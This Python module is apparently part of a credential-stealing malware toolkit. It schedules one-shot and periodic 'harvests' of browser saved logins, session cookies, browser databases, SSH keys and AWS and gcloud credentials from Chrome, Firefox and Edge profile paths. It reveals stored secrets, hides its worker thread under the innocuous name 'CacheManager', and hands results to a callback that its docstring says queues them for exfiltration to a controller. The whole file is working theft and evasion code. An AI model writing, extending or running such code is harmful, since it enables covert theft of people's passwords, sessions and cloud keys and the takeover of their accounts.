"""
Harvest scheduler — orchestrates credential and data harvesting.

Supports:
  - One-shot and periodic harvesting modes
  - Change detection (only re-harvest when source files are modified)
  - Fleet integration (trigger harvest via controller command)
  - Results encrypted and queued for sync/exfiltration

Usage::

    from harvest.scheduler import HarvestScheduler

    scheduler = HarvestScheduler(config)
    results = scheduler.run_harvest()     # one-shot
    scheduler.start_periodic()            # background periodic
    scheduler.stop()
"""

from __future__ import annotations

import base64
import hashlib
import json
import logging
import os
import threading
import time
from collections.abc import Callable
from pathlib import Path
from typing import Any

from utils.secure_string import SecureString

logger = logging.getLogger(__name__)


def _jsonable(value: Any) -> Any:
    """Recursively convert values to JSON-serialisable primitives."""
    if isinstance(value, SecureString):
        return value.reveal()
    if isinstance(value, bytes):
        return base64.b64encode(value).decode("ascii")
    if isinstance(value, dict):
        return {str(k): _jsonable(v) for k, v in value.items()}
    if isinstance(value, (list, tuple, set)):
        return [_jsonable(v) for v in value]
    if isinstance(value, (str, int, float, bool)) or value is None:
        return value
    return str(value)


class HarvestScheduler:
    """Orchestrates harvesting with scheduling and change detection.

    Parameters
    ----------
    config : dict
        Harvest configuration section.
    """

    def __init__(self, config: dict[str, Any] | None = None) -> None:
        cfg = config or {}
        self._interval: float = float(cfg.get("interval_seconds", 3600))  # default: 1 hour
        self._change_detection: bool = bool(cfg.get("change_detection", True))
        self._enabled_sources: list[str] = list(
            cfg.get(
                "sources",
                [
                    "browser_creds",
                    "keys",
                    "session_cookies",
                ],
            )
        )
        self._previous_hashes: dict[str, str] = {}
        self._last_mtime: dict[str, float] = {}
        self._thread: threading.Thread | None = None
        self._stop_event = threading.Event()
        self._last_results: list[dict[str, Any]] = []
        self._data_lock = threading.Lock()
        self._consecutive_failures: int = 0
        self._on_results: Callable[[list[dict[str, Any]]], None] | None = None

    def set_callback(self, fn: Callable[[list[dict[str, Any]]], None] | None) -> None:
        """Register a callback invoked with results after each harvest cycle."""
        self._on_results = fn

    def run_harvest(
        self, sources: list[str] | None = None, *, force: bool = False
    ) -> list[dict[str, Any]]:
        """Run a single harvest cycle across enabled (or overridden) sources.

        Returns JSON-serialisable result dicts with secrets included (operator
        side only; values are never logged).
        """
        results: list[dict[str, Any]] = []
        active_sources = list(sources) if sources is not None else list(self._enabled_sources)

        if "browser_creds" in active_sources:
            if not force and not self._source_files_changed("browser_creds"):
                logger.debug("Skipping browser_creds harvest — no file changes detected")
            else:
                try:
                    from harvest.browser_creds import BrowserCredentialHarvester

                    cred_harvester = BrowserCredentialHarvester()
                    creds = cred_harvester.harvest_all(include_secrets=True)
                    if force or self._should_report(creds, "browser_creds"):
                        for c in creds:
                            c["harvest_type"] = "browser_credential"
                            c["timestamp"] = time.time()
                        results.extend(creds)
                except Exception as exc:
                    logger.debug("Browser credential harvest failed: %s", exc)

        if "keys" in active_sources:
            if not force and not self._source_files_changed("keys"):
                logger.debug("Skipping keys harvest — no file changes detected")
            else:
                try:
                    from harvest.keys import KeyHarvester

                    key_harvester = KeyHarvester()
                    keys = key_harvester.harvest_all(include_secrets=True)
                    if force or self._should_report(keys, "keys"):
                        for k in keys:
                            k["harvest_type"] = "key_or_token"
                            k["timestamp"] = time.time()
                        results.extend(keys)
                except Exception as exc:
                    logger.debug("Key harvest failed: %s", exc)

        if "browser_data" in active_sources:
            if not force and not self._source_files_changed("browser_data"):
                logger.debug("Skipping browser_data harvest — no file changes detected")
            else:
                try:
                    from harvest.browser_data import BrowserDataHarvester

                    data_harvester = BrowserDataHarvester()
                    data = data_harvester.harvest_all()
                    if force or self._should_report(data, "browser_data"):
                        for d in data:
                            d["harvest_type"] = "browser_data"
                            d["timestamp"] = time.time()
                        results.extend(data)
                except Exception as exc:
                    logger.debug("Browser data harvest failed: %s", exc)

        if "session_cookies" in active_sources:
            if not force and not self._source_files_changed("session_cookies"):
                logger.debug("Skipping session_cookies harvest — no file changes detected")
            else:
                try:
                    from harvest.browser_data import BrowserDataHarvester

                    cookie_harvester = BrowserDataHarvester()
                    cookies = cookie_harvester.harvest_session_cookies()
                    if force or self._should_report(cookies, "session_cookies"):
                        for c in cookies:
                            c["harvest_type"] = "session_cookie"
                            c["timestamp"] = time.time()
                        results.extend(cookies)
                except Exception as exc:
                    logger.debug("Session cookie harvest failed: %s", exc)

        results = [_jsonable(item) for item in results if isinstance(item, dict)]

        with self._data_lock:
            self._last_results = results
        logger.debug(
            "Harvest complete: %d items from %d sources", len(results), len(active_sources)
        )
        if self._on_results is not None:
            try:
                self._on_results(results)
            except Exception as exc:
                logger.debug("Harvest results callback failed: %s", exc)
        return results

    def start_periodic(self) -> None:
        """Start periodic harvesting in a background thread."""
        if self._thread is not None:
            return
        self._stop_event.clear()
        self._thread = threading.Thread(
            target=self._periodic_loop,
            name="CacheManager",  # innocuous thread name
            daemon=True,
        )
        self._thread.start()

    def stop(self) -> None:
        self._stop_event.set()
        if self._thread and self._thread.is_alive():
            self._thread.join(timeout=10)
        self._thread = None

    def get_last_results(self) -> list[dict[str, Any]]:
        with self._data_lock:
            return list(self._last_results)

    def get_status(self) -> dict[str, Any]:
        return {
            "enabled_sources": self._enabled_sources,
            "interval_seconds": self._interval,
            "change_detection": self._change_detection,
            "last_result_count": len(self.get_last_results()),
            "running": self._thread is not None and self._thread.is_alive(),
        }

    # ── File modification time check ──────────────────────────────────

    @staticmethod
    def _source_db_files(source: str) -> list[str]:
        """Return candidate DB file paths for a given harvest source."""
        home = Path.home()
        paths: list[str] = []
        if source == "browser_creds":
            for candidate in [
                home / ".config" / "google-chrome",
                home / "Library" / "Application Support" / "Google" / "Chrome",
            ]:
                for db in candidate.rglob("Login Data") if candidate.is_dir() else []:
                    paths.append(str(db))
        elif source == "browser_data":
            for candidate in [
                home / ".config" / "google-chrome",
                home / "Library" / "Application Support" / "Google" / "Chrome",
                home / ".mozilla" / "firefox",
                home / "Library" / "Application Support" / "Firefox" / "Profiles",
            ]:
                for db in candidate.rglob("*.sqlite") if candidate.is_dir() else []:
                    paths.append(str(db))
        elif source == "session_cookies":
            for candidate in [
                home / ".config" / "google-chrome",
                home / "Library" / "Application Support" / "Google" / "Chrome",
                home / ".config" / "chromium",
                home / ".config" / "microsoft-edge",
                home / "Library" / "Application Support" / "Microsoft Edge",
                home / ".mozilla" / "firefox",
                home / "Library" / "Application Support" / "Firefox" / "Profiles",
            ]:
                if candidate.is_dir():
                    for name in ("Cookies", "cookies.sqlite"):
                        for db in candidate.rglob(name):
                            paths.append(str(db))
        elif source == "keys":
            for candidate in [
                home / ".ssh",
                home / ".aws" / "credentials",
                home / ".config" / "gcloud",
            ]:
                if candidate.is_file() or candidate.is_dir():
                    paths.append(str(candidate))
        return paths

    def _source_files_changed(self, source: str) -> bool:
        """Return True if any relevant DB files have been modified since last check."""
        db_files = self._source_db_files(source)
        if not db_files:
            return True  # can't determine — assume changed
        latest_mtime = 0.0
        for fp in db_files:
            try:
                latest_mtime = max(latest_mtime, os.path.getmtime(fp))
            except OSError:
                continue
        if latest_mtime == 0.0:
            return True  # no files accessible — assume changed
        prev = self._last_mtime.get(source, 0.0)
        self._last_mtime[source] = latest_mtime
        return latest_mtime > prev

    # ── Change detection ─────────────────────────────────────────────

    def _should_report(self, results: list[dict[str, Any]], source: str) -> bool:
        """Return True if results have changed since the last harvest for this source."""
        if not self._change_detection:
            return True
        content_hash = hashlib.sha256(
            json.dumps(results, sort_keys=True, default=str).encode()
        ).hexdigest()
        with self._data_lock:
            previous = self._previous_hashes.get(source)
            self._previous_hashes[source] = content_hash
        return content_hash != previous

    # ── Periodic loop ────────────────────────────────────────────────

    def _periodic_loop(self) -> None:
        while not self._stop_event.is_set():
            try:
                self.run_harvest()
                self._consecutive_failures = 0
                wait_time = self._interval
            except Exception as exc:
                logger.debug("Periodic harvest error: %s", exc)
                self._consecutive_failures += 1
                wait_time = min(
                    self._interval * (2**self._consecutive_failures),
                    300,  # cap at 5 minutes
                )
            self._stop_event.wait(wait_time)
